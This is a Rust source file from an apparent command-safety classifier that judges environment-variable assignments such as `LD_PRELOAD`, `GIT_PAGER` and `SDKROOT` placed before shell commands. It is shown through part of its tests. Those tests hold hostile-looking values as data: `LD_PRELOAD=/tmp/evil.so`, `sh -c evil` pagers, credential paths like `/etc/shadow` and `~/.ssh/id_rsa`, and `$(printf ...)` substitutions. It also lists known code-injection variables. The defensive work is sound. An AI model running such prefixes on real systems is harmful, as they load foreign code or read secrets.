//! Classifying the `VAR=value` assignments that precede a command.
//!
//! `VAR=value cmd` is not `cmd`. An assignment can make the process run different code, load code
//! from a different place, or reach a different system, without changing the command name the rest
//! of the classifier looks at. `envvars.toml` is the researched list of variables where that is
//! true; this module classifies their values.
//!
//! # Only the listed names are inspected
//!
//! An unlisted assignment is ignored exactly as before, and an absent assignment changes nothing.
//! This adds no denials outside the table. That is the property that makes the list safe to grow one
//! entry at a time, and it is why the earlier "an undeclared name denies" design was abandoned — the
//! set of harmless variables is unbounded (any program may read any name), so an allowlist over it
//! could never be completed.
//!
//! # The value is judged by rules that already exist
//!
//! Nothing here decides whether a name is dangerous in the abstract. `GIT_PAGER=cat` passes because
//! `cat` passes; `GIT_PAGER='sh -c evil'` denies because that command denies. `GIT_DIR=/tmp/evil`
//! denies because `/tmp` is out-of-worktree under the ordinary locus rules. The table only says
//! WHICH rule to apply.
//!
//! See `docs/design/env-prefix-classification.md` for the measurements behind each entry.

use serde::Deserialize;

use crate::verdict::{SafetyLevel, Verdict};

mod apple_dev;
pub(crate) use apple_dev::apple_dev_path_verdict;
pub(crate) use config_dir::uv_config_file_verdict;
mod command_search;
pub(crate) use command_search::names_command_search;
mod config_dir;
mod exported;
mod option_string;
mod prefix;
pub(crate) use exported::exported_verdict;
pub(crate) use prefix::{
    cleared_env_refuses, deferred_env, eager_env, enter_cleared_env, is_plain_assignment_name, is_reading_git_invocation,
    prefix_assignment_verdict, unset_verdict,
};
mod rebind;
use option_string::option_string_verdict;
mod bus_address;
mod ca_path;
mod shell_words;
mod table;
pub(crate) use rebind::{loop_var_verdict, rebinding_verdict};
#[cfg(test)]
pub(crate) use table::declared_twins;
use table::{OptionSyntax, PathFlagEntry, PathRole, ProjectPath, Sep, Unset, rule_of};
#[cfg(test)]
use table::{Rule, TABLE, Table};

#[derive(Deserialize, Debug, Clone, Copy, PartialEq, Eq)]
#[serde(rename_all = "kebab-case")]
pub(crate) enum Shape {
    /// The value is a command line — recursed through `command_verdict`, the same way `sudo X`
    /// classifies its inner command.
    Command,
    /// The value names a path SUPPLYING CODE — gated at the executor locus, as cargo's
    /// `--manifest-path` is. Deliberately not the read rule: reading `/tmp/x.so` is fine, while
    /// loading it into the process is not.
    ExecPath,
    /// Apple developer-toolchain paths (`SDKROOT`, `DEVELOPER_DIR`, `TOOLCHAINS`): judged as
    /// `ExecPath`, while also keeping paths inside an installed Xcode (`/Applications/Xcode*.app`)
    /// or Command Line Tools (`/Library/Developer/CommandLineTools`) approved.
    AppleDevPath,
    /// The value names a path read or written as data — ordinary locus rules.
    DataPath,
    /// The value names a file the process WRITES (a trace or log) — the write locus, so a path
    /// outside the project or into a trusted directory is refused.
    DataWrite,
    /// The variable's effect CANNOT be certified from its own value, because the meaning depends on
    /// another assignment. `GIT_CONFIG_VALUE_0` is a command when `GIT_CONFIG_KEY_0` is
    /// `core.pager` and inert when it is `user.name`; nothing in this per-assignment model can see
    /// the pair. Presence denies (§0 fail-closed), which is also what the FLAG spelling does —
    /// `git -c user.name=x log` already denies because that key is not on git's permitted list.
    Opaque,
    /// The value is a FLAG STRING for an interpreter (`RUBYOPT`, `NODE_OPTIONS`, `RUSTFLAGS`).
    /// Every token must match a researched-inert prefix in the entry's `allowed` list; anything
    /// else denies. Allowlist-shaped, and bounded because each interpreter's accepted set is small
    /// and documented — ruby and perl even refuse `-e` themselves, so the eval vector is already
    /// closed upstream.
    OptionString,
    ConfigDir,
    ConfigFile,
    /// `ExecPath` for a variable that names a settings file or folder: a value written from `/` or
    /// `~` must also be written plainly below the home or the project.
    SettingsPath,
    UvConfigFile,
    /// The value names a rustup toolchain, as `cargo +name` does. A path selects a toolchain
    /// directory whose binaries then run, so only the name shape the `+name` selector admits passes.
    ToolchainName,
    /// The value names at most a file in the folder the command runs in, which is the project's own
    /// code: a word of letters, digits, `_` and `-`. A shell reads the file, so one in front of a
    /// shell is refused (`runs_a_shell_with_a_startup_file`).
    BareWord,
    /// A library or boolean token emitted into Cargo build-script directives (`CXXSTDLIB`,
    /// `CXXSTDLIB_STATIC`). Restricting to plain identifier tokens refuses newlines, flags and paths.
    LibraryName,
    /// The value names the shell a program starts (`SHELL`). Allowed only as one of the shells,
    /// named in full in a standard system bin directory.
    ShellProgram,
    /// The value is the remote shell rsync starts (`RSYNC_RSH`). Allowed only as ssh or rsh with
    /// plain options, the same rule as rsync's `-e`.
    RemoteShell,
    CommandSearch,
    /// The value is pasted into a shell command line a program evaluates (`LANG` and `MANPATH` for
    /// macOS man). Refused when it holds a character the shell would act on there.
    ShellText,
    /// The value is a D-Bus address list. Several addresses are separated by `;`. Allowed only
    /// when every address is a plain local socket: `unix:` with exactly one of `path` or
    /// `abstract`, and an optional `guid`.
    BusAddress,
    /// The value names a trusted CA certificate bundle file or directory list. Only the system's
    /// own CA store paths are approved; project, temporary, and home paths ask.
    CaPath,
    /// Conda's `CONDA_SSL_VERIFY`: truthy booleans or a system CA bundle path.
    CaOrVerifyBool,
    /// Exact allowed strings (`allowed` list) when non-empty; every other value asks.
    AllowedValues,
    CommandLine,
    SplitCommand,
}

/// The shape of a listed variable's value, or `None` for a name we do not inspect.
pub(crate) fn shape_of(name: &str) -> Option<Shape> {
    rule_of(name).map(|r| r.shape)
}

pub(crate) fn judges_presence(name: &str) -> bool {
    rule_of(name).is_some_and(|r| r.presence)
}

/// The verdict for an assignment that may outlive one command: a bare `NAME=value` statement or
/// `export`/`declare` (`lasting`), or a prefix to one command. `RIPGREP_CONFIG_PATH` can make rg
/// follow links, which is judged only for the command it prefixes, so a lasting one is refused.
pub(crate) fn statement_assignment_verdict(name: &str, value: &str, lasting: bool) -> Verdict {
    if lasting && name.strip_suffix('+').unwrap_or(name) == crate::pathctx::RIPGREP_CONFIG_PATH && !value.is_empty() {
        return Verdict::Denied;
    }
    assignment_verdict(name, value)
}

/// The verdict for one `NAME=value` assignment. `Inert` for any name not in the table — the
/// overwhelmingly common case, and the reason this costs nothing for ordinary commands.
pub(crate) fn assignment_verdict(name: &str, value: &str) -> Verdict {
    // `NAME+=VALUE` is bash's APPEND assignment: it sets NAME, not a variable called `NAME+`. A
    // POSIX variable name cannot contain `+`, so a trailing one can only have come from that
    // operator. Normalised here rather than at each call site, so every spelling inherits it —
    // `export LD_PRELOAD+=/tmp/evil.so` and `declare -x LD_PRELOAD+=…` both appended to the real
    // LD_PRELOAD while classifying as the unlisted name `LD_PRELOAD+`, and auto-approved.
    let (name, appends) = name.strip_suffix('+').map_or((name, false), |n| (n, true));
    let Some(rule) = rule_of(name) else {
        return Verdict::Allowed(SafetyLevel::Inert);
    };
    // An EMPTY value un-sets the behaviour rather than pointing it anywhere: `GIT_PAGER=` disables
    // the pager, `LD_PRELOAD=` preloads nothing. Denying that would be a false positive on the one
    // spelling that is unambiguously inert.
    if value.is_empty() && !rule.presence && rule.unset != Unset::Refused && rule.shape != Shape::CommandSearch {
        return Verdict::Allowed(SafetyLevel::Inert);
    }
    match rule.shape {
        Shape::Command if rule.usual.iter().any(|name| name == value) => Verdict::Allowed(SafetyLevel::Inert),
        Shape::Command => program_with_unknown_args_verdict(value),
        Shape::CommandLine => crate::command_verdict(value),
        Shape::SplitCommand => crate::pathgate::command_line_verdict(value),
        Shape::ExecPath => exec_path_verdict(value, !rule.single_value),
        Shape::SettingsPath => worst_element(value, config_dir::settings_path_verdict, !rule.single_value),
        Shape::AppleDevPath => apple_dev::apple_dev_path_verdict(value),
        Shape::DataPath => data_path_verdict(value, !rule.single_value),
        Shape::DataWrite => worst_element(value, crate::engine::resolve::write_target_verdict, !rule.single_value),
        Shape::Opaque => Verdict::Denied,
        Shape::OptionString => option_string_verdict(value, &rule.allowed, &rule.path_flags, &rule.value_flags, rule.syntax),
        Shape::ConfigDir => worst_element(value, config_dir::config_dir_verdict, !rule.single_value),
        Shape::ConfigFile => worst_element(value, config_dir::config_file_verdict, !rule.single_value),
        Shape::UvConfigFile if appends => Verdict::Denied,
        Shape::UvConfigFile => config_dir::uv_config_file_verdict(value),
        Shape::ShellProgram => shell_words::shell_program_verdict(value),
        Shape::RemoteShell => crate::handlers::coreutils::rsync_shell::remote_shell_verdict(value),
        Shape::CommandSearch => command_search::command_search_verdict(name, appends, value),
        Shape::ShellText => shell_words::shell_text_verdict(value),
        Shape::BareWord => {
            if !appends && value.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-')) {
                Verdict::Allowed(SafetyLevel::Inert)
            } else {
                Verdict::Denied
            }
        }
        Shape::BusAddress => bus_address::bus_address_verdict(value),
        Shape::CaPath => ca_path::ca_path_verdict(value, !rule.single_value),
        Shape::CaOrVerifyBool => ca_path::ca_or_verify_bool_verdict(value),
        Shape::AllowedValues if rule.project_path == ProjectPath::On && names_a_path(value) => exec_path_verdict(value, !rule.single_value),
        Shape::AllowedValues => {
            if rule.allowed.iter().any(|v| v == value) {
                Verdict::Allowed(SafetyLevel::Inert)
            } else {
                Verdict::Denied
            }
        }
        Shape::ToolchainName => plain_name_verdict(is_toolchain_name(value)),
        Shape::LibraryName => plain_name_verdict(is_plain_name(value, &['.', '_', '-', '+'])),
    }
}

const SHELLS: &[&str] = &["ash", "bash", "csh", "dash", "fish", "ksh", "sh", "tcsh", "zsh"];

/// Whether `name` is given a startup file in front of a command line that names a shell.
pub(crate) fn runs_a_shell_with_a_startup_file<'a>(name: &str, value: &str, mut words: impl Iterator<Item = &'a str>) -> bool {
    !value.is_empty()
        && shape_of(name) == Some(Shape::BareWord)
        && words.any(|word| word.split_whitespace().any(|w| SHELLS.contains(&w.rsplit('/').next().unwrap_or(w))))
}

/// `GIT_EDITOR=true` is how an editor step is skipped. These take no operand on their own command
/// line, yet do nothing with whatever a caller hands them.
const IGNORES_ITS_ARGUMENTS: &[&str] = &["true", "false", "gtrue", "gfalse", "/bin/true", "/bin/false", "/usr/bin/true", "/usr/bin/false"];

pub(crate) fn program_with_unknown_args_verdict(value: &str) -> Verdict {
    let bare = crate::command_verdict(value);
    if !bare.is_allowed() {
        return bare;
    }
    let trimmed = value.trim();
    if trimmed.is_empty() {
        return Verdict::Denied;
    }
    if IGNORES_ITS_ARGUMENTS.contains(&trimmed) {
        return bare;
    }
    let Some(script) = crate::cst::parse(trimmed) else {
        return Verdict::Denied;
    };
    if script.0.len() != 1 {
        return Verdict::Denied;
    }
    let stmt = &script.0[0];
    if stmt.op.is_some() || stmt.pipeline.bang || stmt.pipeline.commands.len() != 1 {
        return Verdict::Denied;
    }
    let crate::cst::Cmd::Simple(simple) = &stmt.pipeline.commands[0] else {
        return Verdict::Denied;
    };
    if !simple.redirs.is_empty() {
        return Verdict::Denied;
    }
    let u = crate::parse::UNKNOWN_CONTENT;
    let probe1 = format!("{trimmed} {u}");
    let Some(probed_script) = crate::cst::parse(&probe1) else {
        return Verdict::Denied;
    };
    let Some(crate::cst::Cmd::Simple(probed_simple)) = probed_script.0.first().and_then(|s| s.pipeline.commands.first()) else {
        return Verdict::Denied;
    };
    if probed_script.0.len() != 1 || probed_simple.words.len() <= simple.words.len() {
        return Verdict::Denied;
    }
    let c = crate::cst::opaque::CONTENT_PROBE;
    [probe1, format!("{trimmed} {u} {u}"), format!("{trimmed} '{}'", c.replace('\'', "'\\''"))]
        .into_iter()
        .fold(bare, |verdict, cmd| verdict.combine(crate::command_verdict(&cmd)))
}

fn plain_name_verdict(valid: bool) -> Verdict {
    if valid { Verdict::Allowed(SafetyLevel::Inert) } else { Verdict::Denied }
}

fn names_a_path(value: &str) -> bool {
    value.contains('/') || value.starts_with(['.', '~'])
}
pub(crate) fn is_toolchain_name(name: &str) -> bool {
    is_plain_name(name, &['.', '_', '-'])
}

fn is_plain_name(name: &str, extra: &[char]) -> bool {
    !name.is_empty()
        && !name.contains("__SAFE_CHAINS_")
        && name.starts_with(|c: char| c.is_ascii_alphanumeric())
        && name.chars().all(|c| c.is_ascii_alphanumeric() || extra.contains(&c))
}

/// A path supplying CODE, judged at the EXECUTOR locus — the rule cargo's `--manifest-path` uses.
/// Code from the worktree is the project's own and already trusted; code from `/tmp`, `$HOME` or a
/// system path is foreign and denies.
///
/// Deliberately NOT the read rule. `cat /tmp/x.so` is a perfectly ordinary read, so a read-locus
/// test would admit `LD_PRELOAD=/tmp/x.so`. Loading that file into the process is a different act
/// from reading it.
///
/// A colon-separated list is judged by its WORST element: one attacker-controlled entry is enough,
/// because the loader searches all of them.
fn exec_path_verdict(value: &str, split_list: bool) -> Verdict {
    // `execute_file_verdict` IS the executor-locus rule — the same function pathgate's `exec` role
    // uses for `cargo --manifest-path`. Reused rather than re-derived: an earlier cut compared
    // `classify_locus(p) <= Worktree` and admitted `/tmp`, because the locus ladder orders by the
    // blast radius of a WRITE (`temp` sits below `worktree`) and not by trust for EXECUTION.
    worst_element(value, crate::engine::resolve::execute_file_verdict, split_list)
}

/// A path read or written as DATA — the ordinary read locus, which already refuses credential and
/// system paths while allowing the worktree.
fn data_path_verdict(value: &str, split_list: bool) -> Verdict {
    worst_element(value, crate::engine::resolve::read_content_verdict, split_list)
}

/// Delegates to the ONE shared rule so the environment gate and the flag gate cannot drift apart
/// again — they had separate copies and disagreed on `x:/tmp/evil`.
fn worst_element(value: &str, judge: fn(&str) -> Verdict, split_list: bool) -> Verdict {
    crate::engine::resolve::worst_path_element(value, judge, split_list)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_table_parses_and_covers_the_measured_vectors() {
        for name in [
            "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "BASH_ENV", "PYTHONPATH", "PHPRC", "PHP_INI_SCAN_DIR", "RUSTC_WRAPPER",
            "GIT_SSH_COMMAND", "GIT_DIR", "DOTNET_STARTUP_HOOKS", "PERL5LIB", "RUBYLIB", "CLASSPATH", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS",
            "JDK_JAVA_OPTIONS", "GOFLAGS", "LUA_INIT", "JULIA_LOAD_PATH", "JULIA_DEPOT_PATH", "R_PROFILE_USER",
        ] {
            assert!(shape_of(name).is_some(), "envvars.toml is missing a measured vector: {name}");
        }
    }

    #[test]
    fn a_negated_program_is_not_a_program_name() {
        assert!(program_with_unknown_args_verdict("echo").is_allowed());
        assert!(!program_with_unknown_args_verdict("! echo").is_allowed());
    }

    #[test]
    fn a_project_program_path_need_not_start_with_a_dot() {
        for path in ["bin/java", "tools/jdk/bin/java", "./bin/java"] {
            assert!(assignment_verdict("JAVACMD", path).is_allowed(), "{path}");
        }
        for foreign in ["/tmp/java", "~/java", "../java"] {
            assert!(!assignment_verdict("JAVACMD", foreign).is_allowed(), "{foreign}");
        }
    }

    #[test]
    fn a_single_program_path_is_not_split_at_a_colon() {
        assert!(assignment_verdict("JAVACMD", "./vendor:/bin/java").is_allowed());
    }

    /// The shared list rule: split only when asked, and never split a URL.
    #[test]
    fn worst_path_element_splits_only_a_list_and_never_a_url() {
        use crate::engine::resolve::{execute_file_verdict, worst_path_element};

        // As a LIST, an out-of-workspace element condemns the whole value.
        assert!(!worst_path_element("./ok:/tmp/evil", execute_file_verdict, true).is_allowed());
        assert!(!worst_path_element("/tmp/evil:./ok", execute_file_verdict, true).is_allowed());
        assert!(worst_path_element("./a:./b", execute_file_verdict, true).is_allowed());

        // As a SINGLE value the same string is one filename, judged whole. This is what lets the
        // env spelling agree with the flag spelling, which judges it the same way.
        assert!(worst_path_element("x:/tmp/evil", execute_file_verdict, false).is_allowed());
        assert!(!worst_path_element("x:/tmp/evil", execute_file_verdict, true).is_allowed());

        // A URL is never a path list. Splitting `https://example.com` into `https` and
        // `//example.com` denied every curl invocation in the suite.
        for url in ["https://example.com", "http://a.b/c", "ssh://host/path"] {
            assert!(
                worst_path_element(url, execute_file_verdict, true).is_allowed()
                    == worst_path_element(url, execute_file_verdict, false).is_allowed(),
                "splitting changed the verdict for a URL: {url}"
            );
        }

        // Splitting can only ever be STRICTER, never looser — the property that makes it the safe
        // default for anything not explicitly marked single-valued.
        for v in ["./a", "/tmp/x", "a:b", ":/:", "./ok:/etc/shadow", "x", "/", ".."] {
            let split = worst_path_element(v, execute_file_verdict, true).is_allowed();
            let whole = worst_path_element(v, execute_file_verdict, false).is_allowed();
            assert!(!split || whole, "splitting was LOOSER than judging whole for {v:?}");
        }
    }

    /// A variable declared `single_value` must not be split, and one that is not must be.
    ///
    /// The direction matters and is not symmetric: a real LIST judged whole is a fail-open
    /// (`PYTHONPATH=/tmp/evil:/ok` matches no locus rule as one string), while a single value
    /// split is merely stricter. So splitting is the default and `single_value` is the exception.
    #[test]
    fn list_variables_still_split_and_single_value_ones_do_not() {
        for listy in ["PYTHONPATH", "CLASSPATH", "PERL5LIB", "RUBYLIB", "NODE_PATH"] {
            assert!(
                !assignment_verdict(listy, "/tmp/evil:./ok").is_allowed(),
                "{listy} stopped splitting; an out-of-workspace element now rides in behind a prefix"
            );
        }
        for single in ["BORG_RSH", "RSYNC_RSH", "BORG_REMOTE_PATH", "RUSTFMT", "DEVELOPER_DIR", "TOOLCHAINS", "SDKROOT"] {
            assert!(!assignment_verdict(single, "/tmp/evil").is_allowed(), "{single} must still refuse a foreign executor");
            assert!(assignment_verdict(single, "ssh").is_allowed(), "{single} must still accept a bare name on $PATH");
        }
    }

    /// A variable tagged with its FLAG twin must classify the same as that flag, value for value.
    ///
    /// Gating one spelling and leaving the other open is not a partial fix — the open spelling is a
    /// complete bypass, and the closed one reads as done while it is not. Every executor flag gated
    /// in the registry was reachable through its environment twin until these were paired:
    /// `borg --rsh /tmp/evil` denied while `BORG_RSH=/tmp/evil borg` sailed through.
    ///
    /// Checks EQUALITY rather than "both deny", so it fails in both directions: an env twin that
    /// stays open, and a flag that over-denies a value its twin accepts. The corpus spans a foreign
    /// path, a workspace path and a bare name, and the pair must discriminate between them — a
    /// tag whose two sides agree only by refusing everything proves nothing.
    #[test]
    fn a_tagged_env_var_classifies_the_same_as_its_flag_twin() {
        let twins = super::declared_twins();
        assert!(!twins.is_empty(), "no env/flag twins are declared; the guard would be vacuous");

        let mut failures = Vec::new();
        for (name, flag_tmpl, base) in &twins {
            let mut verdicts = Vec::new();
            // Widened after the metamorphic fuzz target found a disagreement on `:/:` that the
            // original three values missed. Three values was never a proof; these span the shapes
            // that actually distinguish the two gates - colons, traversal, roots, bare names.
            for value in [
                "/tmp/evil", "./bin/tool", "ssh", ":/:", "x:/tmp/evil", "a:b", "..", "/", "./a:./b", "~/.ssh/id_rsa", ".", "/etc/shadow",
                "sub/dir/tool",
                // Command LINES. Every value above is a single token, so the corpus could not see
                // the case where one gate treats the value as a path and the other as a command:
                // `--rsh 'sh -c evil'` was auto-approved (the pathgate pre-filter skipped it as
                // "not path-shaped") while `BORG_RSH='sh -c evil'` denied. The nightly fuzz found
                // only a lookalike symptom (`fiLe:~`) because its transform excludes whitespace,
                // so this shape has to be carried here.
                "sh -c evil", "ssh -p 2222", "/bin/sh -c x",
            ] {
                // Multi-word values are quoted so both spellings still see ONE value; unquoted,
                // the extra words would become separate arguments and the two forms would stop
                // denoting the same operation.
                let quoted = if value.contains(char::is_whitespace) { format!("'{value}'") } else { value.to_string() };
                let flag_form = flag_tmpl.replace("{v}", &quoted);
                let env_form = format!("{name}={quoted} {base}");
                let by_flag = crate::is_safe_command(&flag_form);
                let by_env = crate::is_safe_command(&env_form);
                if by_flag != by_env {
                    failures.push(format!("{name}: `{flag_form}` -> {by_flag} but `{env_form}` -> {by_env}"));
                }
                verdicts.push(by_flag);
            }
            if super::shape_of(name) == Some(super::Shape::Opaque) {
                if !crate::is_safe_command(base) || !verdicts.iter().all(|v| !*v) {
                    failures.push(format!("{name}: opaque twin must allow `{base}` and refuse every non-empty value"));
                }
            } else if verdicts.iter().all(|v| *v) || verdicts.iter().all(|v| !*v) {
                failures.push(format!(
                    "{name}: the pair never discriminates (every value classifies the same), so \
                     agreement between the spellings proves nothing"
                ));
            }
        }
        assert!(failures.is_empty(), "env/flag twin mismatches:\n  {}", failures.join("\n  "));
    }

    #[test]
    fn a_rustup_toolchain_is_a_name_never_a_path() {
        for base in ["cargo fmt --check", "cargo build", "rustc --version", "cargo clippy"] {
            for value in ["stable", "nightly", "nightly-2026-10-01", "1.97.1", "stable-aarch64-apple-darwin", "my_toolchain"] {
                let cmd = format!("RUSTUP_TOOLCHAIN={value} {base}");
                assert_eq!(crate::is_safe_command(&cmd), crate::is_safe_command(base), "{cmd}");
            }
            for value in
                ["/tmp/evil", "./evil", "evil/", "../evil", "~/evil", "a/b", "a\\\\b", ".", "..", ".hidden", "-x", "$HOME", "'a b'"]
            {
                let cmd = format!("RUSTUP_TOOLCHAIN={value} {base}");
                assert!(!crate::is_safe_command(&cmd), "{cmd}");
                let exported = format!("export RUSTUP_TOOLCHAIN={value}; {base}");
                assert!(!crate::is_safe_command(&exported), "{exported}");
                let via_env = format!("env RUSTUP_TOOLCHAIN={value} {base}");
                assert!(!crate::is_safe_command(&via_env), "{via_env}");
                let run = format!("rustup run {value} {base}");
                assert!(!crate::is_safe_command(&run), "{run}");
            }
        }
    }

    #[test]
    fn every_rustup_toolchain_spelling_takes_a_name_and_refuses_a_path() {
        let spellings = [
            "RUSTUP_TOOLCHAIN={v} cargo build",
            "env RUSTUP_TOOLCHAIN={v} cargo build",
            "cargo +{v} build",
            "rustc +{v} --version",
            "rustup run {v} cargo build",
            "rustup doc --toolchain {v} --std",
            "rustup doc --toolchain={v} --std",
            "rustup component list --toolchain {v}",
            "rustup target list --toolchain {v}",
            "rustup target add --toolchain {v} wasm32-unknown-unknown",
            "rustup target remove --toolchain={v} wasm32-unknown-unknown",
            "rustup toolchain list --toolchain {v}",
            "rustup which --toolchain {v} cargo",
        ];
        for spelling in spellings {
            for name in ["stable", "nightly-2026-10-01", "1.97.1"] {
                let cmd = spelling.replace("{v}", name);
                assert!(crate::is_safe_command(&cmd), "{cmd}");
            }
            for path in [
                "/tmp/evil", "./evil", "~/evil", "../evil", "\"/tmp/evil\"", "stable-x/../../tmp/evil", "-x", "\"a$(printf '../evil')\"",
                "a$(printf '../evil')",
            ] {
                let cmd = spelling.replace("{v}", path);
                assert!(!crate::is_safe_command(&cmd), "{cmd}");
            }
        }
    }

    mod p2828_apple_dev_settings_tests {
        use proptest::prelude::*;

        #[test]
        fn sdkroot_judges_outside_paths_plain_names_and_xcode_paths_across_commands_and_spellings() {
            let bases = [
                "xcodebuild build", "xcrun --find clang", "xcrun swift-format lint Sources/", "swift --version", "clang --version",
                "cc --version", "cargo check", "make -n",
            ];
            for base in bases {
                assert!(crate::is_safe_command(base), "sanity: base should allow: {base}");
                for evil in ["../evil", "/tmp/evil", "~/evil", "/etc/evil", "/Applications/XcodeEvil.app/Contents/Developer", "$HOME/evil"]
                {
                    for cmd in [
                        format!("SDKROOT={evil} {base}"),
                        format!("export SDKROOT={evil}; {base}"),
                        format!("env SDKROOT={evil} {base}"),
                        format!("declare -x SDKROOT={evil}; {base}"),
                    ] {
                        assert!(!crate::is_safe_command(&cmd), "outside SDKROOT was allowed: {cmd}");
                    }
                }
                for ok in [
                    "macosx",
                    "iphoneos",
                    "iphonesimulator",
                    "macosx27.3",
                    "iphoneos18.2",
                    "iphonesimulator18.0",
                    "./Local.sdk",
                    "/Applications/Xcode.app/Contents/Developer/Platforms/MacOSX.platform/Developer/SDKs/MacOSX.sdk",
                    "/Applications/Xcode-16.2.app/Contents/Developer/Platforms/iPhoneOS.platform/Developer/SDKs/iPhoneOS.sdk",
                    "/Library/Developer/CommandLineTools/SDKs/MacOSX.sdk",
                    "/Library/Developer/CommandLineTools/SDKs/MacOSX27.2.sdk",
                ] {
                    for cmd in [format!("SDKROOT={ok} {base}"), format!("export SDKROOT={ok}; {base}"), format!("env SDKROOT={ok} {base}")]
                    {
                        assert!(crate::is_safe_command(&cmd), "valid SDKROOT was denied: {cmd}");
                    }
                }
            }
            assert!(!crate::is_safe_command("SDKROOT=../evil swiftc --version"));
            assert!(!crate::is_safe_command("export SDKROOT=/tmp/evil; swiftc --version"));
            assert!(!super::assignment_verdict("SDKROOT", "../evil").is_allowed());
            assert!(!super::assignment_verdict("SDKROOT", "/tmp/evil").is_allowed());
            assert!(super::assignment_verdict("SDKROOT", "macosx").is_allowed());
            assert!(
                super::assignment_verdict(
                    "SDKROOT",
                    "/Applications/Xcode.app/Contents/Developer/Platforms/MacOSX.platform/Developer/SDKs/MacOSX.sdk"
                )
                .is_allowed()
            );
            assert!(super::assignment_verdict("SDKROOT", "/Library/Developer/CommandLineTools/SDKs/MacOSX.sdk").is_allowed());
        }

        #[test]
        fn developer_dir_and_toolchains_admit_installed_xcode_and_clt_while_denying_outside() {
            for var in ["DEVELOPER_DIR", "TOOLCHAINS"] {
                for evil in ["../evil", "/tmp/evil", "~/evil", "/Applications/XcodeEvil.app/Contents/Developer", "/Library/Developer/Evil"]
                {
                    for cmd in [
                        format!("{var}={evil} xcrun --find clang"),
                        format!("{var}={evil} xcodebuild build"),
                        format!("env {var}={evil} clang --version"),
                    ] {
                        assert!(!crate::is_safe_command(&cmd), "outside {var} was allowed: {cmd}");
                    }
                }
                for ok in [
                    "default",
                    "swift",
                    "./Developer",
                    "/Applications/Xcode.app",
                    "/Applications/Xcode.app/Contents/Developer",
                    "/Applications/Xcode-beta.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain",
                    "/Library/Developer/CommandLineTools",
                    "/Library/Developer/CommandLineTools/usr/bin",
                ] {
                    for cmd in [format!("{var}={ok} xcrun --find clang"), format!("{var}={ok} xcodebuild build")] {
                        assert!(crate::is_safe_command(&cmd), "valid {var} was denied: {cmd}");
                    }
                }
            }
        }

        #[test]
        fn xcodebuild_and_xcrun_arguments_match_env_verdicts() {
            let allowed_sdks = [
                "",
                "macosx",
                "iphoneos",
                "iphonesimulator",
                "macosx27.3",
                "./Local.sdk",
                "/Applications/Xcode.app/Contents/Developer/Platforms/MacOSX.platform/Developer/SDKs/MacOSX.sdk",
                "/Library/Developer/CommandLineTools/SDKs/MacOSX.sdk",
            ];
            let denied_sdks = [
                "../evil",
                "/tmp/evil",
                "~/evil",
                "/Applications/XcodeEvil.app/Contents/Developer",
                "/Applications/Xcode.app/../Evil.app/Contents/Developer",
                "/Applications/Xcode.app/Contents/../../../tmp/evil",
                "/Library/Developer/CommandLineTools/../Evil",
            ];

            for v in allowed_sdks {
                let forms = [
                    format!("SDKROOT='{v}' xcodebuild build"),
                    format!("xcodebuild build SDKROOT='{v}'"),
                    format!("xcodebuild build 'SDKROOT[sdk=macosx*]={v}'"),
                    format!("xcodebuild -sdk '{v}' build"),
                    format!("SDKROOT='{v}' xcrun --find clang"),
                    format!("xcrun --sdk '{v}' --find clang"),
                    format!("xcrun --sdk='{v}' --find clang"),
                ];
                for cmd in forms {
                    assert!(crate::is_safe_command(&cmd), "valid SDK form was denied: {cmd}");
                }
            }

            for v in denied_sdks {
                let forms = [
                    format!("SDKROOT='{v}' xcodebuild build"),
                    format!("xcodebuild build SDKROOT='{v}'"),
                    format!("xcodebuild build 'SDKROOT[sdk=iphoneos*]={v}'"),
                    format!("xcodebuild -sdk '{v}' build"),
                    format!("SDKROOT='{v}' xcrun --find clang"),
                    format!("xcrun --sdk '{v}' --find clang"),
                    format!("xcrun --sdk='{v}' --find clang"),
                    format!("xcrun --sdk '{v}' swift-format lint Sources/"),
                ];
                for cmd in forms {
                    assert!(!crate::is_safe_command(&cmd), "outside SDK form was allowed: {cmd}");
                }
            }

            for v in
                ["default", "./XcodeDefault.xctoolchain", "/Applications/Xcode.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain"]
            {
                for cmd in [
                    format!("TOOLCHAINS='{v}' xcodebuild build"),
                    format!("xcodebuild build TOOLCHAINS='{v}'"),
                    format!("xcodebuild -toolchain '{v}' build"),
                    format!("TOOLCHAINS='{v}' xcrun --find clang"),
                    format!("xcrun --toolchain '{v}' --find clang"),
                ] {
                    assert!(crate::is_safe_command(&cmd), "valid toolchain form was denied: {cmd}");
                }
            }

            for v in ["../evil", "/tmp/evil", "/Applications/XcodeEvil.app/Contents/Developer/Toolchains/X.xctoolchain"] {
                for cmd in [
                    format!("TOOLCHAINS='{v}' xcodebuild build"),
                    format!("xcodebuild build TOOLCHAINS='{v}'"),
                    format!("xcodebuild -toolchain '{v}' build"),
                    format!("TOOLCHAINS='{v}' xcrun --find clang"),
                    format!("xcrun --toolchain '{v}' --find clang"),
                ] {
                    assert!(!crate::is_safe_command(&cmd), "outside toolchain form was allowed: {cmd}");
                }
            }

            assert!(crate::is_safe_command("xcodebuild build DEVELOPER_DIR=/Applications/Xcode.app/Contents/Developer"));
            assert!(crate::is_safe_command("xcodebuild build DEVELOPER_DIR=/Library/Developer/CommandLineTools"));
            assert!(!crate::is_safe_command("xcodebuild build DEVELOPER_DIR=../evil"));
            assert!(!crate::is_safe_command("xcodebuild build DEVELOPER_DIR=/tmp/evil"));
        }

        proptest! {
            #[test]
            fn equivalent_spellings_of_xcode_and_clt_paths_keep_the_same_verdict(
                use_clt in any::<bool>(),
                use_data_volume in any::<bool>(),
                lowercase in any::<bool>(),
                extra_slashes in 1usize..=3,
                dot_insert in any::<bool>(),
                inner_hop in any::<bool>(),
                trailing_slash in any::<bool>(),
            ) {
                let s = "/".repeat(extra_slashes);
                let dot = if dot_insert { "/." } else { "" };
                let tail = if trailing_slash { "/" } else { "" };
                let is_macos = crate::engine::resolve::regions::current_os() == "macos";
                let vol = if use_data_volume && is_macos { "/System/Volumes/Data" } else { "" };
                let mut path = if use_clt {
                    let hop = if inner_hop { "/usr/../SDKs" } else { "/SDKs" };
                    format!("{vol}{s}Library{dot}{s}Developer{s}CommandLineTools{hop}/MacOSX.sdk{tail}")
                } else {
